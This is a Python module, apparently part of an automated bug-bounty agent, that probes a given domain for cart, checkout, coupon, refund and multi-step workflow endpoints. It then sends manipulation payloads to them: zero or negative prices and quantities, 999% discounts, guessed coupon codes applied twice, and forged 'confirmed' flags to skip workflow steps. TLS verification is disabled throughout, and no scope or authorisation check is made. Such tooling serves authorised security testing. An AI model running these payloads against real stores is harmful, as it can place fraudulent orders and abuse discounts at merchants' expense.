"""
Bug Bounty Agent - Payment & Workflow Logic Attack Module
Price manipulation, coupon abuse, workflow bypass, business logic flaws.
The bugs that scanners can't find but pay the most.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import json
import logging
import re

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# Payment-related endpoints
PAYMENT_PATHS = [
    "/api/cart", "/api/checkout", "/api/order", "/api/payment",
    "/api/purchase", "/cart", "/checkout", "/order",
    "/api/v1/cart", "/api/v1/checkout", "/api/v1/order",
    "/api/basket", "/api/v1/basket", "/basket",
    "/api/coupon", "/api/discount", "/api/promo",
    "/api/v1/coupon", "/coupon/apply", "/apply-coupon",
    "/api/refund", "/refund", "/api/v1/refund",
]

# Workflow endpoints (multi-step processes)
WORKFLOW_PATHS = [
    "/api/verify", "/api/confirm", "/api/approve",
    "/api/step2", "/api/step3", "/api/finalize",
    "/api/v1/verify", "/api/v1/confirm",
    "/confirm", "/verify", "/approve", "/finalize",
]


async def hunt_payment_logic(domain: str, endpoints: list = None, forms: list = None) -> dict:
    """Hunt for payment manipulation and workflow bypass bugs."""
    results = {"findings": [], "tested": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Phase 1: Find payment/cart endpoints
    live_payment = []
    live_workflow = []

    async def probe(url: str, category: list):
        async with sem:
            try:
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                    url, follow_redirects=True
                )
                results["tested"] += 1
                if resp.status_code not in [404]:
                    category.append({"url": url, "status": resp.status_code, "length": len(resp.content.decode('utf-8', errors='replace'))})
            except Exception:
                pass

    tasks = []
    for path in PAYMENT_PATHS:
        tasks.append(probe(f"{base_url}{path}", live_payment))
    for path in WORKFLOW_PATHS:
        tasks.append(probe(f"{base_url}{path}", live_workflow))
    await asyncio.gather(*tasks)

    # Phase 2: Price manipulation tests
    async def test_price_manipulation(url: str):
        async with sem:
            price_payloads = [
                {"price": 0},
                {"price": -1},
                {"price": 0.01},
                {"amount": 0},
                {"amount": -100},
                {"total": 0},
                {"quantity": -1},
                {"discount": 100},
                {"discount": 999},
            ]
            for payload in price_payloads:
                try:
                    resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                        url, json=payload, follow_redirects=True
                    )
                    results["tested"] += 1

                    if resp.status_code in [200, 201]:
                        body = resp.content.decode('utf-8', errors='replace').lower()
                        # Check if the manipulation was accepted
                        if any(w in body for w in ["success", "order", "confirmed", "created", "accepted"]):
                            results["findings"].append({
                                "type": "Payment Manipulation",
                                "severity": "critical",
                                "location": url,
                                "evidence": f"Server accepted manipulated price/amount payload: {json.dumps(payload)}. Response indicates success.",
                                "payload": json.dumps(payload),
                                "remediation": "Validate prices server-side. Never trust client-submitted prices or totals. Re-calculate totals from database.",
                            })
                            return
                except Exception:
                    pass

    # Phase 3: Coupon abuse
    async def test_coupon_abuse(url: str):
        async with sem:
            coupon_payloads = [
                {"code": "DISCOUNT100", "coupon": "DISCOUNT100"},
                {"code": "FREE", "coupon": "FREE"},
                {"code": "TEST", "coupon": "TEST"},
                {"code": "ADMIN", "coupon": "ADMIN"},
            ]
            for payload in coupon_payloads:
                try:
                    # Apply coupon twice
                    resp1 = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                        url, json=payload, follow_redirects=True
                    )
                    resp2 = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                        url, json=payload, follow_redirects=True
                    )
                    results["tested"] += 2

                    if resp1.status_code == 200 and resp2.status_code == 200:
                        if "applied" in resp2.text.lower() or "success" in resp2.text.lower():
                            results["findings"].append({
                                "type": "Coupon Double-Apply",
                                "severity": "high",
                                "location": url,
                                "evidence": "Coupon can be applied multiple times. Possible price reduction exploit.",
                                "payload": json.dumps(payload),
                                "remediation": "Track coupon usage server-side. Limit to one use per user/order.",
                            })
                            return
                except Exception:
                    pass

    # Phase 4: Workflow bypass (skip steps)
    async def test_workflow_bypass(url: str):
        async with sem:
            try:
                # Try to access final step directly
                for method in ["GET", "POST"]:
                    if method == "GET":
                        resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                            url, follow_redirects=True
                        )
                    else:
                        resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                            url, json={"confirmed": True}, follow_redirects=True
                        )
                    results["tested"] += 1

                    if resp.status_code == 200 and len(resp.content.decode('utf-8', errors='replace')) > 100:
                        body = resp.content.decode('utf-8', errors='replace').lower()
                        if any(w in body for w in ["confirm", "success", "approved", "complete", "verified"]):
                            results["findings"].append({
                                "type": "Workflow Bypass",
                                "severity": "high",
                                "location": url,
                                "evidence": f"Final workflow step accessible directly without completing prior steps ({method}). Process can be bypassed.",
                                "payload": f"{method} {url}",
                                "remediation": "Validate completion of all prior steps server-side before allowing final step. Use server-side state tracking.",
                            })
                            return
            except Exception:
                pass

    # Run all tests
    tasks2 = []
    for ep in live_payment[:5]:
        tasks2.append(test_price_manipulation(ep["url"]))
        if "coupon" in ep["url"].lower() or "discount" in ep["url"].lower():
            tasks2.append(test_coupon_abuse(ep["url"]))

    for ep in live_workflow[:5]:
        tasks2.append(test_workflow_bypass(ep["url"]))

    if tasks2:
        await asyncio.gather(*tasks2)

    return results
